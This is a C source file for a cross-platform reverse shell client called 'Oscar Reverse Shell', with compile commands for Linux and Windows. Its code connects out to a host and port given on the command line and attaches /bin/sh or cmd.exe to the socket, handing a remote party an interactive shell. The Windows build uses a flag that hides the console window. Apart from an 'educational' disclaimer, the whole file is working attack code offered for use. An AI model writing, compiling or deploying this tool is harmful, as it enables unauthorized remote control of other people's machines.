/*
 * =====================================================
 * Oscar Reverse Shell - Windows/Linux (C Version)
 * For Educational & Security Research Purposes Only
 * =====================================================
 *
 * Compile (Linux):  gcc -O2 -o client shell.c
 * Compile (Win):    gcc -O2 -o client.exe shell.c -lws2_32 -mwindows
 *   or cross:       x86_64-w64-mingw32-gcc -O2 -o client.exe shell.c -lws2_32
 *
 * Usage: ./client <IP> <PORT>
 * Example: ./client 192.168.1.100 4444
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#ifdef _WIN32

#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>

#pragma comment(lib, "ws2_32.lib")   /* MSVC; MinGW uses -lws2_32 */

typedef SOCKET socket_t;
#define SOCK_INVALID   INVALID_SOCKET
#define sock_close     closesocket

#else /* POSIX */

#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <netinet/in.h>

typedef int socket_t;
#define SOCK_INVALID   (-1)
#define sock_close     close

#endif

static int resolve_address(const char *host, struct sockaddr_in *addr)
{
    /* host was not a dotted IP -> try DNS */
    struct addrinfo hints, *res = NULL;
    memset(&hints, 0, sizeof hints);
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(host, NULL, &hints, &res) != 0 || res == NULL)
        return -1;
    *addr = *(struct sockaddr_in *)res->ai_addr;
    freeaddrinfo(res);
    return 0;
}

int main(int argc, char *argv[])
{
    if (argc != 3) {
        printf("Usage: %s <IP> <PORT>\n", argv[0]);
        printf("Example: %s 127.0.0.1 4444\n", argv[0]);
        return 1;
    }

    const char *ip = argv[1];
    int port = atoi(argv[2]);
    if (port < 1 || port > 65535) {
        fprintf(stderr, "[-] Invalid port: %d\n", port);
        return 1;
    }

    struct sockaddr_in server_addr;
    memset(&server_addr, 0, sizeof server_addr);
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons((unsigned short)port);

    if (inet_pton(AF_INET, ip, &server_addr.sin_addr) != 1) {
        if (resolve_address(ip, &server_addr) != 0) {
            fprintf(stderr, "[-] Cannot resolve address: %s\n", ip);
            return 1;
        }
    }

#ifdef _WIN32
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        fprintf(stderr, "[-] WSAStartup failed: %d\n", WSAGetLastError());
        return 1;
    }
    socket_t sockfd = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
#else
    socket_t sockfd = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
#endif

    if (sockfd == SOCK_INVALID) {
#ifdef _WIN32
        fprintf(stderr, "[-] Socket creation failed: %d\n", WSAGetLastError());
        WSACleanup();
#else
        perror("[-] Socket creation failed");
#endif
        return 1;
    }

    if (connect(sockfd, (struct sockaddr *)&server_addr, sizeof server_addr) < 0) {
#ifdef _WIN32
        fprintf(stderr, "[-] Connection failed: %d\n", WSAGetLastError());
        closesocket(sockfd);
        WSACleanup();
#else
        perror("[-] Connection failed");
        close(sockfd);
#endif
        return 1;
    }

    printf("[+] Connected to %s:%d\n", ip, port);

#ifdef _WIN32
    /* Windows: cmd.exe with its stdio attached to the socket. */
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof si);
    ZeroMemory(&pi, sizeof pi);
    si.cb = sizeof si;
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput  = (HANDLE)sockfd;
    si.hStdOutput = (HANDLE)sockfd;
    si.hStdError  = (HANDLE)sockfd;

    char cmdline[] = "cmd.exe";
    if (!CreateProcessA(NULL, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
        fprintf(stderr, "[-] CreateProcess failed: %lu\n", GetLastError());
        closesocket(sockfd);
        WSACleanup();
        return 1;
    }

    WaitForSingleObject(pi.hProcess, INFINITE);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    closesocket(sockfd);
    WSACleanup();
    return 0;

#else
    /* POSIX: hand the socket to a shell process. */
    char *shell[] = { "/bin/sh", NULL };

    dup2(sockfd, 0);
    dup2(sockfd, 1);
    dup2(sockfd, 2);

    execve("/bin/sh", shell, NULL);

    perror("[-] execve failed");
    close(sockfd);
    return 1;
#endif
}